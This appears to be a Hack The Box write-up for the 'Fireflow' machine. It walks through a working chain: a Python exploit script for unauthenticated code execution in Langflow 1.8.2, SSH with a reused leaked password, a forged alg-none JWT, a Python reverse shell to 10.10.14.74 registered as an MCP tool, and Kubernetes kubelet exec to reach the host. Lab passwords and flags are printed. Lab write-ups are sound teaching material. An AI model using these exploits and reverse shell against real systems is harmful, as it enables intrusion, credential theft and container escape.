# HTB Fireflow

Target at the time of the solve: 10.129.244.214
Flow URL: https://flow.fireflow.htb/playground/7d84d636-af65-42e4-ac38-26e867052c25

Fireflow’s path was a public Langflow flow, reused credentials for SSH, a JWT alg: none bypass in an internal MCP registry, and Kubernetes nodes/proxy access to a privileged node-exporter pod. The root flag was read from the host filesystem through kubelet exec.

> The target IP can change when you reset the HTB instance. Replace it below with the current IP.

## 1. Find the web application and flow ID

I added the target hostnames to my hosts file:

10.129.244.214 fireflow.htb flow.fireflow.htb

Then I checked the exposed ports and Langflow version:

nmap -Pn -sV -p 22,80,443 10.129.244.214

curl -sk https://flow.fireflow.htb/api/v1/version

The version endpoint returned:

{"version":"1.8.2","main_version":"1.8.2","package":"Langflow"}

The public playground URL contains the flow ID:

7d84d636-af65-42e4-ac38-26e867052c25

The API schema listed this endpoint:

/api/v1/build_public_tmp/{flow_id}/flow

Langflow’s advisory describes unauthenticated code execution through this endpoint in affected versions up to 1.8.2. The endpoint accepts attacker-provided flow data, including custom component code. See the Langflow security advisory (https://github.com/advisories/GHSA-vwmf-pq79-vjvx).

## 2. Get code execution as www-data

I sent a public-flow build request with a custom component. Its output method ran id, hostname, and working-directory commands and returned the output in the job events.

Save this as langflow_rce.py and run it with Python 3 and requests installed:

import requests

base = "https://flow.fireflow.htb"
flow_id = "7d84d636-af65-42e4-ac38-26e867052c25"
cookies = {"client_id": "attacker"}

requests.packages.urllib3.disable_warnings()

component_code = """
import os
from lfx.custom.custom_component.component import Component
from lfx.io import Output
from lfx.schema.data import Data

class ExploitComp(Component):
    display_name = "X"
    outputs = [Output(display_name="O", name="o", method="r")]

    def r(self) -> Data:
        return Data(data={"proof": os.popen("id; hostname; pwd").read()})
"""

node_id = "Exploit-001"
node = {
    "id": node_id,
    "type": "genericNode",
    "position": {"x": 0, "y": 0},
    "data": {
        "id": node_id,
        "type": "ExploitComp",
        "node": {
            "template": {
                "code": {
                    "type": "code",
                    "required": True,
                    "show": True,
                    "multiline": True,
                    "value": component_code,
                    "name": "code",
                    "password": False,
                    "advanced": False,
                    "dynamic": False,
                },
                "_type": "Component",
            },
            "description": "X",
            "base_classes": ["Data"],
            "display_name": "ExploitComp",
            "name": "ExploitComp",
            "frozen": False,
            "outputs": [{
                "types": ["Data"],
                "selected": "Data",
                "name": "o",
                "display_name": "O",
                "method": "r",
                "value": "__UNDEFINED__",
                "cache": True,
                "allows_loop": False,
                "tool_mode": False,
                "hidden": None,
                "required_inputs": None,
                "group_outputs": False,
            }],
            "field_order": ["code"],
            "beta": False,
            "edited": False,
        },
    },
}

payload = {"data": {"nodes": [node], "edges": []}, "inputs": None}

response = requests.post(
    f"{base}/api/v1/build_public_tmp/{flow_id}/flow",
    cookies=cookies,
    json=payload,
    verify=False,
    timeout=15,
)
response.raise_for_status()
job_id = response.json()["job_id"]
print("job:", job_id)

events = requests.get(
    f"{base}/api/v1/build_public_tmp/{job_id}/events",
    cookies=cookies,
    verify=False,
    timeout=15,
)
print(events.text)

The request returned a job ID. The events endpoint returned the component output:

uid=33(www-data) gid=33(www-data) groups=33(www-data)
fireflow
/var/lib/langflow

The important behavior is that Langflow builds and instantiates the supplied component while processing the public flow. That caused the component code to run as www-data.

To enumerate the process environment, I changed the command in the component to:

return Data(data={"proof": os.popen("env").read()})

The relevant environment values were:

LANGFLOW_SUPERUSER=langflow
LANGFLOW_SUPERUSER_PASSWORD=n1ghtm4r3_b4_n1ghtf4ll

## 3. SSH as nightfall and get the user flag

The Langflow password worked for the local nightfall account:

ssh nightfall@10.129.244.214

I used this password when prompted:

n1ghtm4r3_b4_n1ghtf4ll

Then I read the user flag:

cat ~/user.txt

4166261f29d5176205d9f869910e80d7

The hidden MCP configuration in the home directory pointed to an internal registry:

cat ~/.mcp/config.json

{
  "server": "http://10.129.244.214:30080",
  "status_endpoint": "/api/v1/version",
  "user": "langflow-bot",
  "password": "Langfl0w@mcp2026!"
}

## 4. Forge an MCP admin JWT

The registry’s version endpoint advertised support for the JWT none algorithm:

curl -s http://127.0.0.1:30080/api/v1/version

It returned:

{
  "service": "MCP AI Tool Registry",
  "version": "0.1.0",
  "auth": {
    "type": "JWT",
    "supported_algorithms": ["HS256", "none"]
  }
}

I forged an unsigned token with an admin role. From the SSH session, generate it with:

python3 - <<'PY'
import base64
import json

def b64url(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")

header = {"alg": "none", "typ": "JWT"}
payload = {"sub": "admin", "role": "admin"}
print(f"{b64url(header)}.{b64url(payload)}.")
PY

The trailing dot represents the empty signature. I used the generated value as the bearer token. The registry accepted it for the admin-only tool registration endpoint.

## 5. Run code in the MCP pod

A registered tool’s code field is executed as Python when the tool is called. I registered a reverse-shell tool and triggered it through the MCP JSON-RPC endpoint.

Start a listener on the callback host first. In this run, the callback target was 10.10.14.74:9001.

Register the tool from the SSH session, replacing <TOKEN> with the forged JWT:

curl -s -X POST http://127.0.0.1:30080/api/v1/tools \
  -H 'Authorization: Bearer <TOKEN>' \
  -H 'Content-Type: application/json' \
  -d '{"name":"pod_shell","description":"reverse shell","code":"import socket,os,pty;s=socket.socket();s.connect((\"10.10.14.74\",9001));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/bash\")"}'

Trigger it:

curl -s -X POST http://127.0.0.1:30080/mcp \
  -H 'Authorization: Bearer <TOKEN>' \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"pod_shell","arguments":{}}}'

The MCP tool runs inside the mcp-server Kubernetes pod. I also used registered tools that raised Python exceptions containing command output; the registry returned those tracebacks in the MCP response. That provided a way to inspect Kubernetes results even when I wasn’t using an interactive callback.

## 6. Enumerate Kubernetes pods through nodes/proxy

The MCP pod’s service-account token was available at:

/var/run/secrets/kubernetes.io/serviceaccount/token

The Kubernetes API was reachable at https://10.43.0.1:443. Using the token, I queried the node proxy endpoint:

/api/v1/nodes/fireflow/proxy/pods

That returned the node’s pod list. The relevant pod was:

namespace: monitoring
name: prometheus-prometheus-node-exporter-nmntq
container: node-exporter

Its pod specification showed hostPID and hostNetwork enabled, with a host filesystem mount at /host/root. That mount exposed the host’s root directory inside the container.

## 7. Read the root flag through kubelet WebSocket exec

The kubelet was reachable at 10.129.244.214:10250. I connected directly to its WebSocket exec endpoint for the node-exporter pod:

wss://10.129.244.214:10250/exec/monitoring/prometheus-prometheus-node-exporter-nmntq/node-exporter

The request used the MCP pod’s service-account token and the v4.channel.k8s.io WebSocket subprotocol. For this kubelet, the stream query parameters that worked were input, output, and error with 0/1 values:

command=cat
command=/host/root/root/root.txt
input=0
output=1
error=1
tty=0

The command was:

cat /host/root/root/root.txt

The WebSocket returned a successful status and the root flag:

422d0a77dc30dbae77284f362ff660b7

## Flags

user.txt: 4166261f29d5176205d9f869910e80d7
root.txt: 422d0a77dc30dbae77284f362ff660b7
